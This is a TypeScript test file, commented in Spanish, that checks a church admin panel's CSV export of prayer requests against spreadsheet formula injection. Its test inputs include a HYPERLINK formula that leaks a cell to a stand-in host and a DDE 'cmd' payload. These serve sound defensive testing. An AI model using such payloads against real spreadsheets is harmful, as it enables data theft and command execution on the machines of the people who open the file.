import { describe, it, expect } from "vitest";
import { readFileSync } from "node:fs";
import path from "node:path";
import {
  csvPeticiones,
  formatearTelefono,
  type PeticionCsv,
} from "@/app/(admin)/admin/_components/peticion-contacto";
import { celdaCsv, filaCsv } from "@/src/utils/csv";

/*
 * CSV que descarga el panel de peticiones. Lo que escribe cualquier persona en
 * el formulario público termina en el Excel o Google Sheets del equipo
 * pastoral: una celda que empieza con = + - @, tabulación o retorno de carro se
 * lee como fórmula (inyección de fórmulas en CSV). Un apóstrofo al inicio la
 * deja como texto; de paso, un teléfono "+56 9 …" ya no se ve como #ERROR!.
 */

const BOM = String.fromCharCode(0xfeff);

/** Lee un CSV (RFC 4180: comillas dobles, "" es una comilla) como una planilla. */
function leerCsv(texto: string): string[][] {
  const filas: string[][] = [];
  let fila: string[] = [];
  let celda = "";
  let entreComillas = false;
  for (let i = 0; i < texto.length; i++) {
    const c = texto[i];
    if (entreComillas) {
      if (c !== '"') {
        celda += c;
      } else if (texto[i + 1] === '"') {
        celda += '"';
        i++;
      } else {
        entreComillas = false;
      }
    } else if (c === '"') {
      entreComillas = true;
    } else if (c === ",") {
      fila.push(celda);
      celda = "";
    } else if (c === "\n") {
      fila.push(celda);
      filas.push(fila);
      fila = [];
      celda = "";
    } else {
      celda += c;
    }
  }
  fila.push(celda);
  filas.push(fila);
  return filas;
}

/** Filas del CSV de csvPeticiones (sin el BOM, que debe estar al inicio). */
function filasDe(peticiones: PeticionCsv[], conContacto: boolean): string[][] {
  const csv = csvPeticiones(peticiones, conContacto);
  expect(csv.startsWith(BOM)).toBe(true);
  return leerCsv(csv.slice(BOM.length));
}

/** ¿Una planilla leería esta celda como fórmula? */
const pareceFormula = (celda: string) => /^[=+\-@\t\r\n]/.test(celda);

function peticion(cambios: Partial<PeticionCsv> = {}): PeticionCsv {
  return {
    nombre: "Marisol",
    apellido: "Quintanilla",
    motivo: "Sanidad",
    descripcion: "Por la salud de mi hermana.",
    leido: false,
    acepta_contacto: true,
    telefono: "56998765432",
    correo: "marisol.q@ejemplo.cl",
    ...cambios,
  };
}

const CABECERA = ["Nombre", "Apellido", "Motivo", "Descripción", "Estado"];
const CABECERA_CONTACTO = [...CABECERA, "Pidió contacto", "Teléfono", "Correo"];

describe("celdaCsv · inyección de fórmulas", () => {
  it.each([
    ["=", '=HYPERLINK("https://malo.example/?d="&A1,"Ver")'],
    ["+", "+56 9 1234 5678"],
    ["-", "-2+3+cmd|' /C calc'!A0"],
    ["@", "@SUMA(A1:A9)"],
    ["tabulación", "\t=1+1"],
    ["retorno de carro", "\r=1+1"],
    ["salto de línea", "\n=1+1"],
  ])("antepone un apóstrofo si empieza con %s", (_, texto) => {
    const celda = celdaCsv(texto);
    expect(celda.startsWith(`"'`)).toBe(true);
    expect(leerCsv(celda)).toEqual([[`'${texto}`]]);
  });

  it("no toca un texto que tiene esos signos más adelante", () => {
    for (const texto of [
      "María = Sanidad",
      "ana+ccm@gmail.com",
      "Juan-Pablo",
      "56 9 1234 5678",
      "Oren por mí @ casa",
    ]) {
      expect(leerCsv(celdaCsv(texto))).toEqual([[texto]]);
    }
  });
});

describe("celdaCsv · comillas", () => {
  it("siempre va entre comillas, con las comillas internas duplicadas", () => {
    expect(celdaCsv("María")).toBe(`"María"`);
    expect(celdaCsv(`Dijo "amén", y se fue`)).toBe(`"Dijo ""amén"", y se fue"`);
    expect(celdaCsv(`="1"`)).toBe(`"'=""1"""`);
  });

  it("null y undefined son una celda vacía", () => {
    expect(celdaCsv(null)).toBe(`""`);
    expect(celdaCsv(undefined)).toBe(`""`);
  });

  it("los saltos de línea quedan dentro de la celda", () => {
    const texto = `Por mi mamá.\nY por mi trabajo, "urgente".`;
    expect(leerCsv(celdaCsv(texto))).toEqual([[texto]]);
  });
});

describe("filaCsv", () => {
  it("separa por comas y protege cada celda", () => {
    const fila = filaCsv(["Ana", "=1+1", null, "a,b"]);
    expect(fila).toBe(`"Ana","'=1+1","","a,b"`);
    expect(leerCsv(fila)).toEqual([["Ana", "'=1+1", "", "a,b"]]);
  });
});

describe("csvPeticiones", () => {
  it("empieza con BOM, para que Excel respete los acentos", () => {
    const csv = csvPeticiones([peticion()], true);
    expect(csv.charCodeAt(0)).toBe(0xfeff);
    expect(csv.slice(BOM.length).startsWith(`"Nombre",`)).toBe(true);
  });

  it("con contacto: 8 columnas y el teléfono legible, como texto", () => {
    expect(filasDe([peticion()], true)).toEqual([
      CABECERA_CONTACTO,
      [
        "Marisol",
        "Quintanilla",
        "Sanidad",
        "Por la salud de mi hermana.",
        "Nueva",
        "Sí",
        "'+56 9 9876 5432",
        "marisol.q@ejemplo.cl",
      ],
    ]);
  });

  it("quien no pidió contacto: «No» y las celdas de contacto vacías", () => {
    const [, fila] = filasDe(
      [peticion({ leido: true, acepta_contacto: false, telefono: null, correo: null })],
      true,
    );
    expect(fila.slice(4)).toEqual(["Atendida", "No", "", ""]);
  });

  it("sin las columnas de contacto en la BD: 5 columnas, sin inventar un «No»", () => {
    const sinContacto = peticion({ acepta_contacto: false, telefono: null, correo: null });
    expect(filasDe([sinContacto], false)).toEqual([
      CABECERA,
      ["Marisol", "Quintanilla", "Sanidad", "Por la salud de mi hermana.", "Nueva"],
    ]);
  });

  it("teléfonos: el chileno legible y el extranjero con +, ambos como texto", () => {
    const filas = filasDe(
      [peticion(), peticion({ telefono: "5491123456789", correo: null })],
      true,
    );
    expect(filas.slice(1).map((f) => f[6])).toEqual([
      `'${formatearTelefono("56998765432")}`,
      "'+5491123456789",
    ]);
    expect(filas[2][7]).toBe("");
  });

  it("ninguna celda queda como fórmula y lo escrito se conserva tras el apóstrofo", () => {
    const PELIGROSOS = ["=", "+", "-", "@", "\t", "\r", "\n"];
    const peticiones = PELIGROSOS.map((p, i) =>
      peticion({
        nombre: `${p}Nombre${i}`,
        apellido: `${p}Apellido`,
        motivo: `${p}Motivo`,
        descripcion: `${p}HYPERLINK("https://malo.example","clic"), "urgente"\ny más`,
        correo: `${p}ana@ejemplo.cl`,
        leido: i % 2 === 0,
      }),
    );
    const filas = filasDe(peticiones, true);
    // Las comas, comillas y saltos de línea de lo escrito no parten filas.
    expect(filas).toHaveLength(peticiones.length + 1);
    for (const [i, fila] of filas.slice(1).entries()) {
      expect(fila).toHaveLength(CABECERA_CONTACTO.length);
      for (const celda of fila) {
        expect(pareceFormula(celda), JSON.stringify(celda)).toBe(false);
      }
      const p = peticiones[i];
      expect(fila.slice(0, 4)).toEqual(
        [p.nombre, p.apellido, p.motivo, p.descripcion].map((v) => `'${v}`),
      );
      expect(fila[7]).toBe(`'${p.correo}`);
    }
  });

  it("sin peticiones: sólo la cabecera", () => {
    expect(csvPeticiones([], true)).toBe(BOM + filaCsv(CABECERA_CONTACTO));
    expect(filasDe([], false)).toEqual([CABECERA]);
  });

  it("peticion-contacto.ts importa de src/utils/csv y no deja un BOM literal", () => {
    const src = readFileSync(
      path.join(process.cwd(), "app/(admin)/admin/_components/peticion-contacto.ts"),
      "utf8",
    );
    expect(src).toMatch(/from "@\/src\/utils\/csv"/);
    expect(src).not.toContain(BOM);
  });
});
